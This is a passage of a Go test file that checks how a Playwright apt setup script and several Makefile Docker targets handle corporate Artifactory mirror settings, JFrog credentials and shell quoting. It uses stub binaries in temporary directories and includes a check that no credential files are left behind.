				wantErrMsg: "JFROG_USER must not be empty",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				aptRoot := t.TempDir()
				aptDir := filepath.Join(aptRoot, "etc-apt")
				authConf := filepath.Join(aptDir, "auth.conf.d", "jfrog.conf")
				binDir := filepath.Join(aptRoot, "bin")
				if err := os.MkdirAll(binDir, 0o755); err != nil {
					t.Fatal(err)
				}
				nodeExit := "0"
				if tc.failNode {
					nodeExit = "42"
				}
				realNode, err := exec.LookPath("node")
				if err != nil {
					t.Fatal(err)
				}
				nodeStub := "#!/bin/sh\nif [ \"${1:-}\" = \"-e\" ]; then exec \"" + realNode + "\" \"$@\"; fi\necho \"UMASK=$(umask)\"\necho \"PW_HOST=${PLAYWRIGHT_DOWNLOAD_HOST:-}\"\nif [ -f \"" + authConf + "\" ]; then echo \"MODE=$(ls -ld \"" + authConf + "\" | cut -c1-10)\"; cat \"" + authConf + "\"; fi\nexit " + nodeExit + "\n"
				if err := os.WriteFile(filepath.Join(binDir, "node"), []byte(nodeStub), 0o755); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(filepath.Join(binDir, "apt-get"), []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(filepath.Join(binDir, "chmod"), []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
					t.Fatal(err)
				}
				env := []string{
					"PATH=" + binDir + string(os.PathListSeparator) + os.Getenv("PATH"),
					"APT_MIRROR=" + tc.mirror,
					"APT_SECURITY_MIRROR=" + tc.sec,
					"PLAYWRIGHT_DOWNLOAD_HOST=" + tc.pwHost,
					"JFROG_USER=" + tc.user,
				}
				_, out, errOut, err := runInTmp(t, pwAptScript, env, tc.secret,
					"/etc/apt", aptDir,
					"/ms-playwright", filepath.Join(aptRoot, "ms-playwright"),
					"/var/lib/apt/lists/*", filepath.Join(aptRoot, "lists-unused"),
				)
				assertNoLeakedCredFiles(t, aptRoot)
				if tc.wantErr || tc.wantErrMsg != "" {
					if err == nil {
						t.Fatalf("expected error (%q), got nil (out=%q err=%q)", tc.wantErrMsg, out, errOut)
					}
					if tc.wantErrMsg != "" && !strings.Contains(errOut, tc.wantErrMsg) {
						t.Fatalf("stderr %q missing %q", errOut, tc.wantErrMsg)
					}
					return
				}
				if err != nil {
					t.Fatalf("unexpected error: %v (out=%q err=%q)", err, out, errOut)
				}
				for _, w := range tc.wantAuth {
					if !strings.Contains(out, w) {
						t.Errorf("playwright apt output %q missing %q", out, w)
					}
				}
			})
		}
	})
}

func TestMakefileDockerMirrorArgs(t *testing.T) {
	if _, err := exec.LookPath("make"); err != nil {
		t.Skip("make not available")
	}

	targets := []string{
		"docker-generator",
		"docker-controller",
		"docker-browser-generator",
		"docker-java-vuser-runner",
	}

	mirrorVars := []string{
		"BASE_REGISTRY=artifactory.corp.internal/docker-virtual",
		"GOPROXY=https://artifactory.corp.internal/artifactory/api/go/go-virtual,https://backup.corp.internal/go|direct",
		"GOSUMDB=off",
		"NPM_CONFIG_REGISTRY=https://artifactory.corp.internal/artifactory/api/npm/npm-virtual/",
		"APK_MIRROR=https://artifactory.corp.internal/artifactory/alpine-virtual",
		"APT_MIRROR=https://artifactory.corp.internal/artifactory/debian-virtual",
		"APT_SECURITY_MIRROR=https://artifactory.corp.internal/artifactory/debian-security-virtual",
		"PLAYWRIGHT_DOWNLOAD_HOST=https://artifactory.corp.internal/artifactory/playwright-remote",
		"JFROG_USER=ci'builder",
	}
	const tokenFile = "/tmp/my secrets/jfrog token"

	for _, target := range targets {
		t.Run(target+"_with_mirrors_shell_parsed", func(t *testing.T) {
			args := append([]string{"-C", "..", "-n", target}, mirrorVars...)
			args = append(args, "JFROG_TOKEN_FILE="+tokenFile)
			out, err := exec.Command("make", args...).CombinedOutput()
			if err != nil {
				t.Fatalf("make -n %s failed: %v\n%s", target, err, out)
			}
			rawCmd := strings.TrimSpace(string(out))

			stub := `docker() { printf '%s\0' "$@"; }; ` + rawCmd
			parsed, err := exec.Command("sh", "-eu", "-c", stub).CombinedOutput()
			if err != nil {
				t.Fatalf("shell parsing of make -n %s failed: %v\nraw: %s\nout: %s", target, err, rawCmd, parsed)
			}
			argv := strings.Split(strings.TrimSuffix(string(parsed), "\x00"), "\x00")
			got := make(map[string]bool, len(argv))
			for i := 0; i < len(argv)-1; i++ {
				if argv[i] == "--build-arg" || argv[i] == "--secret" {
					got[argv[i]+" "+argv[i+1]] = true
				}
			}
			for _, kv := range mirrorVars {
				want := "--build-arg " + kv
				if !got[want] {
					t.Errorf("parsed argv for %s missing %q; got argv=%q", target, want, argv)
				}
			}
			wantSecret := "--secret id=jfrog_token,src=" + tokenFile
			if !got[wantSecret] {
				t.Errorf("parsed argv for %s missing exact secret %q; got argv=%q", target, wantSecret, argv)
			}
		})

		t.Run(target+"_defaults", func(t *testing.T) {
			args := []string{
				"-C", "..", "-n", target,
				"BASE_REGISTRY=",
				"GOPROXY=",
				"GOSUMDB=",
				"NPM_CONFIG_REGISTRY=",
				"APK_MIRROR=",
				"APT_MIRROR=",
				"APT_SECURITY_MIRROR=",
				"PLAYWRIGHT_DOWNLOAD_HOST=",
				"JFROG_USER=",
				"JFROG_TOKEN_FILE=",
			}
			out, err := exec.Command("make", args...).CombinedOutput()
			if err != nil {
				t.Fatalf("make -n %s (defaults) failed: %v\n%s", target, err, out)
			}
			cmdText := string(out)
			for _, forbidden := range []string{
				"--build-arg 'BASE_REGISTRY=",
				"--build-arg 'GOPROXY=",
				"--build-arg 'GOSUMDB=",
				"--build-arg 'NPM_CONFIG_REGISTRY=",
				"--build-arg 'APK_MIRROR=",
				"--build-arg 'APT_MIRROR=",
				"--build-arg 'APT_SECURITY_MIRROR=",
				"--build-arg 'PLAYWRIGHT_DOWNLOAD_HOST=",
				"--build-arg 'JFROG_USER=",
				"--secret ",
			} {
				if strings.Contains(cmdText, forbidden) {
					t.Errorf("make -n %s (defaults) unexpectedly contained %q:\n%s", target, forbidden, cmdText)
				}
			}
		})
	}
}
